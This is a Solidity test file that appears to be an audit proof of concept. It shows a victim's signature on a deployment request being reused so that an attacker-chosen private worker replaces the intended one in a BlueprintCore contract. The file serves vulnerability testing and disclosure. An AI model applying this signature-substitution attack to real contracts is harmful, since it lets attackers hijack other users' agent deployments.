// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

contract Exploit_232_L05_r2 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant ATTACKER = address(0xBEEF);
    address constant ATTACKER_WORKER = address(0xCAFE);

    function _setup() private returns (address victim) {
        victim = vm.addr(VICTIM_PK);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);

        address victim = _setup();

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithWhitelistUsersWithSig.selector,
            projectId,
            base64Proposal,
            ATTACKER_WORKER,
            serverURL,
            1,
            sig
        );

        bool ok = _bypass("privateWorkerSubstitution", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 requestID = blueprint.latestDeploymentRequestID(victim);
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, ATTACKER_WORKER, "worker not substituted");
        assertEq(blueprint.latestProjectID(victim), projectId, "project not created for victim");
    }
}

